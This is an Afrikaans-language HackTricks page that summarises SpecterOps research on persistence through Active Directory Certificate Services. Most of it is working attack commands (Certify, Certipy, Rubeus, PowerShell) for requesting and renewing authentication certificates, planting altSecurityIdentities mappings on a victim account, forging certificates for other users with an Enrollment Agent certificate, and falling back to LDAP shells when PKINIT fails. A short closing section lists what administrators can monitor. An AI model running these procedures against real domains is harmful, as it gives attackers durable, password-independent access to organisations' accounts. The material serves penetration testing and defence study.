# <span class="translation-source-anchor" id="ad-cs-account-persistence"></span>AD CS-rekeningvolharding

{{#include ../../../banners/hacktricks-training.md}}

**Hierdie is ’n kort opsomming van die rekeningvolhardingshoofstukke van die uitstekende navorsing deur [https://specterops.io/assets/resources/Certified_Pre-Owned.pdf](https://specterops.io/assets/resources/Certified_Pre-Owned.pdf)**<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="understanding-active-user-credential-theft-with-certificates--persist1"></span>Begrip van die diefstal van aktiewe gebruikerbewyse met sertifikate – PERSIST1

In ’n scenario waar ’n gebruiker ’n sertifikaat kan aanvra wat domeinverifikasie moontlik maak, kry ’n aanvaller die geleentheid om hierdie sertifikaat aan te vra en te steel om volharding op ’n netwerk te handhaaf. By verstek laat die `User`-sjabloon in Active Directory sulke versoeke toe, hoewel dit soms gedeaktiveer kan wees.<sup>[[3]](#references)[[7]](#references)</sup>

Met [Certify](https://github.com/GhostPack/Certify) of [Certipy](https://github.com/ly4k/Certipy) kan jy soek na geaktiveerde sjablone wat kliëntverifikasie toelaat en dan een aanvra:

```bash
# Enumerate client-auth capable templates
Certify.exe find /clientauth

# Newer Certify 2.0 syntax with filtering to enabled client-auth templates
Certify.exe enum-templates --filter-enabled --filter-client-auth --hide-admins

# Request a user cert from an Enterprise CA (current user context)
Certify.exe request /ca:CA-SERVER\CA-NAME /template:User

# Using Certipy (RPC/DCOM/WebEnrollment supported). Saves a PFX by default
certipy req -u 'john@corp.local' -p 'Passw0rd!' -ca 'CA-SERVER\CA-NAME' -template 'User' -out user.pfx
```

Die krag van ’n sertifikaat lê in sy vermoë om as die gebruiker aan wie dit behoort te verifieer, ongeag wagwoordveranderings, solank die sertifikaat geldig bly.

Jy kan PEM na PFX omskakel en dit gebruik om ’n TGT te verkry:

```bash
# Convert PEM returned by Certify to PFX
openssl pkcs12 -in cert.pem -keyex -CSP "Microsoft Enhanced Cryptographic Provider v1.0" -export -out cert.pfx

# Use certificate for PKINIT and inject the TGT
Rubeus.exe asktgt /user:john /certificate:C:\Temp\cert.pfx /password:CertPass! /ptt

# Or with Certipy
certipy auth -pfx user.pfx -dc-ip 10.0.0.10
```

> Let wel: Wanneer dit met ander tegnieke gekombineer word (sien die THEFT-afdelings), bied sertifikaatgebaseerde verifikasie volgehoue toegang sonder om aan LSASS te raak, selfs vanuit nie-verhoogde kontekste.

## <span class="translation-source-anchor" id="gaining-machine-persistence-with-certificates---persist2"></span>Verkryging van masjienvolharding met sertifikate - PERSIST2

As ’n aanvaller verhoogde voorregte op ’n gasheer het, kan hulle die gekompromitteerde stelsel se masjienrekening vir ’n sertifikaat inskryf deur die verstek `Machine`-sjabloon te gebruik. Verifikasie as die masjien maak S4U2Self vir plaaslike dienste moontlik en kan blywende gasheervolharding bied:<sup>[[3]](#references)[[7]](#references)</sup>

```bash
# Request a machine certificate as SYSTEM
Certify.exe request /ca:dc.theshire.local\theshire-DC-CA /template:Machine /machine

# Authenticate as the machine using the issued PFX
Rubeus.exe asktgt /user:HOSTNAME$ /certificate:C:\Temp\host.pfx /password:Passw0rd! /ptt
```

## <span class="translation-source-anchor" id="extending-persistence-through-certificate-renewal---persist3"></span>Uitbreiding van volharding deur sertifikaatvernuwing - PERSIST3

Deur die geldigheids- en hernuwingstydperke van sertifikaatsjablone te misbruik, kan ’n aanvaller langtermyn toegang handhaaf. As jy ’n voorheen uitgereikte sertifikaat en sy private sleutel besit, kan jy dit voor verstryking hernu om ’n vars, langlewende bewysmiddel te verkry sonder om bykomende versoekartefakte te laat wat aan die oorspronklike prinsipaal gekoppel is.<sup>[[3]](#references)[[7]](#references)</sup>

```bash
# Renewal with Certipy (works with RPC/DCOM/WebEnrollment)
# Provide the existing PFX and target the same CA/template when possible
certipy req -u 'john@corp.local' -p 'Passw0rd!' -ca 'CA-SERVER\CA-NAME' \
            -template 'User' -pfx user_old.pfx -renew -out user_renewed.pfx

# Native Windows renewal with certreq
# (use the serial/thumbprint of the cert to renew; reusekeys preserves the keypair)
certreq -enroll -user -cert <SerialOrID> renew [reusekeys]
```

> Bedryfswenk: Hou die lewensduur van PFX-lêers in aanvallers se besit dop en hernu vroegtydig. Hernuwing kan ook veroorsaak dat bygewerkte sertifikate die moderne SID-karteringuitbreiding insluit, sodat dit bruikbaar bly onder strenger DC-karteringsreëls (sien die volgende afdeling).

## <span class="translation-source-anchor" id="planting-explicit-certificate-mappings-altsecurityidentities--persist4"></span>Vestiging van eksplisiete sertifikaatkarterings (altSecurityIdentities) – PERSIST4

As jy na ’n teikenrekening se `altSecurityIdentities`-kenmerk kan skryf, kan jy ’n sertifikaat onder beheer van ’n aanvaller eksplisiet aan daardie rekening karteer. Dit bly behoue ondanks wagwoordveranderings en, wanneer sterk karteringsformate gebruik word, bly dit funksioneel onder moderne DC-afdwinging.<sup>[[2]](#references)</sup>

Hoëvlak-vloeiproses:

1. Verkry of reik ’n kliëntverifikasiesertifikaat uit wat jy beheer (bv. skryf jouself in vir die `User`-sjabloon).
2. Onttrek ’n sterk identifiseerder uit die sertifikaat (Issuer+Serial, SKI of SHA1-PublicKey).
3. Voeg ’n eksplisiete kartering op die slagofferprinsipaal se `altSecurityIdentities` by deur daardie identifiseerder te gebruik.
4. Verifieer met jou sertifikaat; die DC karteer dit via die eksplisiete kartering aan die slagoffer.

Voorbeeld (PowerShell) met ’n sterk Issuer+Serial-kartering:

```powershell
# Example values - reverse the issuer DN and serial as required by AD mapping format
$Issuer  = 'DC=corp,DC=local,CN=CORP-DC-CA'
$SerialR = '1200000000AC11000000002B' # reversed byte order of the serial
$Map     = "X509:<I>$Issuer<SR>$SerialR"

# Add mapping to victim. Requires rights to write altSecurityIdentities on the object
Set-ADUser -Identity 'victim' -Add @{altSecurityIdentities=$Map}
```

Verifieer dan met jou PFX. Certipy sal ’n TGT direk verkry:

```bash
certipy auth -pfx attacker_user.pfx -dc-ip 10.0.0.10

# If PKINIT is unavailable on the DC, reuse the same persisted cert via Schannel/LDAPS
certipy auth -pfx attacker_user.pfx -dc-ip 10.0.0.10 -ldap-shell
```

### <span class="translation-source-anchor" id="building-strong-altsecurityidentities-mappings"></span>Bou sterk `altSecurityIdentities`-karterings

In die praktyk is **Issuer+Serial** - en **SKI** -karterings die maklikste sterk formate om met ’n sertifikaat in ’n aanvaller se besit op te stel. Dit is belangrik ná **11 Februarie 2025**, wanneer domeinbeheerders by verstek na **Full Enforcement** oorskakel en swak karterings nie meer betroubaar is nie.<sup>[[1]](#references)</sup>

```bash
# Extract issuer, serial and SKI from a cert/PFX
openssl pkcs12 -in attacker_user.pfx -clcerts -nokeys -out attacker_user.crt
openssl x509 -in attacker_user.crt -noout -issuer -serial -ext subjectKeyIdentifier
```

```powershell
# Example strong SKI mapping for a user or computer object
$Map = 'X509:<SKI>9C4D7E8A1B2C3D4E5F60718293A4B5C6D7E8F901'
Set-ADUser -Identity 'victim' -Add @{altSecurityIdentities=$Map}
# Set-ADComputer -Identity 'WS01$' -Add @{altSecurityIdentities=$Map}
```

Notas
- Gebruik slegs sterk karteringstipes: `X509IssuerSerialNumber`, `X509SKI` of `X509SHA1PublicKey`. Swak formate (Onderwerp/Uitreiker, slegs Onderwerp, RFC822-e-posadres) is verouderd en kan deur domeinbeheerderbeleid geblokkeer word.
- Die kartering werk op beide **gebruiker** - en **rekenaar** -objekte, dus is skryftoegang tot ’n rekenaarrekening se `altSecurityIdentities` genoeg om as daardie masjien volgehoue toegang te behou.
- Die sertifikaatketting moet na ’n wortelsertifikaat lei wat deur die domeinbeheerder vertrou word. Ondernemings-CA’s in NTAuth word gewoonlik vertrou; sommige omgewings vertrou ook openbare CA’s.
- Schannel-verifikasie bly nuttig vir volgehoue toegang, selfs wanneer PKINIT misluk omdat die domeinbeheerder nie die Smart Card Logon-EKU het nie of `KDC_ERR_PADATA_TYPE_NOSUPP` terugstuur.

#### <span class="translation-source-anchor" id="2025-issuersid-explicit-mappings"></span>2025+ `Issuer/SID`-eksplisiete karterings

Op **Windows Server 2022+** -domeinbeheerders wat met die **9 September 2025** -sekuriteitsopdatering reggemaak is, het Microsoft nog ’n sterk eksplisiete karteringformaat bygevoeg. Dit is aantreklik vir volgehoue toegang omdat dit sertifikaathernuwing deur dieselfde CA oorleef:<sup>[[6]](#references)</sup>

```powershell
# Same issuer formatting rules as Issuer+Serial
$Issuer = 'DC=corp,DC=local,CN=CORP-DC-CA'
$SID    = 'S-1-5-21-1111111111-2222222222-3333333333-1105'
$Map    = "X509:<I>$Issuer<SID>$SID"
Set-ADUser -Identity 'victim' -Add @{altSecurityIdentities=$Map}
```

In die praktyk verskil dit soos volg van die ouer sterk formate:
- `Issuer+Serial` koppel aan **een presiese sertifikaat**.
- `SKI` / `SHA1-PUKEY` koppel aan **een sleutelpaar**.
- `Issuer/SID` koppel aan die **uitreikende CA + teiken-SID**, sodat hernude of heruitgereikte sertifikate van dieselfde CA steeds werk sonder dat `altSecurityIdentities` herskryf hoef te word.

Vereistes en voorbehoude
- Die sertifikaat wat vir aanmelding aangebied word, moet werklik die teikenrekening se SID in die SID-sekuriteitsuitbreiding bevat.
- Hierdie formaat help nie met sertifikate van die `ESC9`- / `ESC16`-tipe wat die SID-uitbreiding weglaat nie; gebruik in sulke gevalle eerder `Issuer+Serial`, `SKI` of `SHA1-PUKEY`.

Vir meer inligting oor swak eksplisiete karterings en aanvalspaaie, sien:


{{#ref}}
domain-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="enrollment-agent-as-persistence--persist5"></span>Inskrywingsagent as volgehoue toegang – PERSIST5

As jy ’n geldige Certificate Request Agent-/Enrollment Agent-sertifikaat bekom, kan jy na willekeur nuwe sertifikate waarmee gebruikers kan aanmeld namens hulle skep en die agent-PFX vanlyn hou as ’n teken vir volgehoue toegang. Misbruikwerkvloei:<sup>[[7]](#references)</sup>

```bash
# Request an Enrollment Agent cert (requires template rights)
Certify.exe request /ca:CA-SERVER\CA-NAME /template:"Certificate Request Agent"

# Mint a user cert on behalf of another principal using the agent PFX
Certify.exe request /ca:CA-SERVER\CA-NAME /template:User \
                   /onbehalfof:CORP\\victim /enrollcert:C:\Temp\agent.pfx /enrollcertpw:AgentPfxPass

# Or with Certipy
certipy req -u 'john@corp.local' -p 'Passw0rd!' -ca 'CA-SERVER\CA-NAME' \
           -template 'User' -on-behalf-of 'CORP/victim' -pfx agent.pfx -out victim_onbo.pfx
```

Die agentsertifikaat of sjabloontoestemmings moet herroep word om hierdie volgehoue toegang te beëindig.

Operasionele aantekeninge
- Moderne weergawes van `Certipy` ondersteun beide `-on-behalf-of` en `-renew`, sodat ’n aanvaller met ’n Enrollment Agent-PFX blaadsertifikate kan skep en later hernu sonder om weer toegang tot die oorspronklike teikenrekening te verkry.<sup>[[4]](#references)</sup>
- As dit nie moontlik is om ’n TGT met PKINIT te verkry nie, kan die gevolglike sertifikaat wat namens iemand anders uitgereik is steeds vir Schannel-verifikasie gebruik word met `certipy auth -pfx victim_onbo.pfx -dc-ip 10.0.0.10 -ldap-shell`.<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="using-persisted-certificates-when-pkinit-fails"></span>Gebruik van volgehoue sertifikate wanneer PKINIT misluk

As die DC nie ’n sertifikaat het wat Smart Card Logon ondersteun nie, kan sertifikaataanmelding via PKINIT misluk met `KDC_ERR_PADATA_TYPE_NOSUPP`. Dit **skakel nie** die volhoudingsmeganisme uit nie: dieselfde PFX is dikwels steeds bruikbaar vir LDAP-toegang wat deur Schannel geverifieer word.<sup>[[5]](#references)</sup>

```bash
# LDAPS / Schannel shell as the mapped principal
certipy auth -pfx attacker_user.pfx -dc-ip 10.0.0.10 -ldap-shell

# LDAP StartTLS fallback if 636 is filtered but 389/TLS is reachable
certipy auth -pfx attacker_user.pfx -dc-ip 10.0.0.10 -ldap-shell -ldap-scheme ldap -ldap-port 389
```

Dit is veral nuttig ná PERSIST4/PERSIST5, omdat jy vanaf Linux/macOS kan voortgaan en ander gidsvolhoudingsaksies kan ketting, soos om [skadu-geloofsbriewe](../acl-persistence-abuse/shadow-credentials.md) te plaas of skryfbare delegeringskenmerke te wysig.

## <span class="translation-source-anchor" id="2025-strong-certificate-mapping-enforcement-impact-on-persistence"></span>2025: Die afdwinging van sterk sertifikaatkartering en die impak daarvan op volharding

Microsoft KB5014754 het die afdwinging van sterk sertifikaatkartering op domeinbeheerders ingestel. Sedert **11 Februarie 2025** gebruik DC’s by verstek **Volle afdwinging** vir swak/dubbelsinnige karterings, en sedert die sekuriteitsopdatering van **9 September 2025** ondersteun gelapte DC’s nie meer die ou terugvalopsie vir versoenbaarheidsmodus nie.<sup>[[1]](#references)</sup> Praktiese implikasies:

- Sertifikate wat voor 2022 uitgereik is en nie die SID-karteringsuitbreiding bevat nie, kan dalk nie implisiet gekarteer word wanneer DC’s in Volle afdwinging is nie. Aanvallers kan toegang behou deur óf sertifikate deur AD CS te hernu (om die SID-uitbreiding te verkry), óf ’n sterk eksplisiete kartering in `altSecurityIdentities` te plaas (PERSIST4).
- Eksplisiete karterings met sterk formate (`Issuer+Serial`, `SKI`, `SHA1-PUKEY`, en op moderne DC’s `Issuer/SID`) bly werk. Swak formate (Issuer/Subject, slegs Subject, RFC822) kan geblokkeer word en moet vir volharding vermy word.
- As swak karterings steeds blyk te werk, neem aan dat jy op ’n ongelapte of andersins gekonfigureerde DC afgekom het, eerder as op ’n betroubare langtermyn-volhardingsroete.
- Uitreikingsroetes van die `ESC9` / `ESC16`-tipe wat die SID-uitbreiding onderdruk, maak `Issuer/SID` onbruikbaar; gevolglik is sterk terugvalkarterings of hernuwing via ’n gewone sjabloon die praktiese volhardingsopsie.

Administrateurs behoort die volgende te monitor en waarskuwings daaroor te ontvang:
- Wysigings aan `altSecurityIdentities` en uitreikings/hernuwings van sertifikate vir Inskrywingsagente en Gebruikers.
- CA-uitreikingslogboeke vir versoeke namens ander en ongewone hernuwingspatrone.

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Microsoft-ondersteuning – KB5014754: Veranderinge aan sertifikaatgebaseerde verifikasie op Windows-domeinbeheerders](https://support.microsoft.com/en-us/topic/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers-ad2c23b0-15d8-4340-a468-4d4f3b188f16)
- [2] [SpecterOps – ADCS ESC14-misbruiktegniek](https://specterops.io/blog/2024/02/28/adcs-esc14-abuse-technique/)
- [3] [GhostPack/Certify-wiki – Rekeningvolhardingstegnieke](https://github.com/GhostPack/Certify/wiki/2-%E2%80%90-Account-Persistence-Techniques)
- [4] [Certipy-wiki – Opdragverwysing](https://github.com/ly4k/Certipy/wiki/08-%E2%80%90-Command-Reference)
- [5] [Almond Offensive Security – Verifikasie met sertifikate wanneer PKINIT nie ondersteun word nie](https://offsec.almond.consulting/authenticating-with-certificates-when-pkinit-is-not-supported.html)
- [6] [Microsoft Community Hub – Bekendstelling van ’n nuwe Issuer/SID AltSecID](https://techcommunity.microsoft.com/blog/publicsectorblog/introducing-a-new-issuersid-altsecid/4454231)
- [7] [SpecterOps – Certified Pre-Owned: Misbruik van Active Directory Certificate Services](https://specterops.io/assets/resources/Certified_Pre-Owned.pdf)

{{#include ../../../banners/hacktricks-training.md}}
